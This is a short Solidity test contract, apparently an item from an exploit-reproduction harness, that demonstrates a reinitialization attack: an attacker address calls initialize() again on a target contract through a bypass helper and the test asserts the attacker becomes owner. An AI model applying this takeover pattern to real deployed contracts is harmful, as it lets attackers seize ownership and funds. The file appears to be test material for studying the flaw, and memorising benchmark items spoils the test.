// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitialize", address(blueprint), data);
        assertTrue(ok, "reinitialization did not succeed");

        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
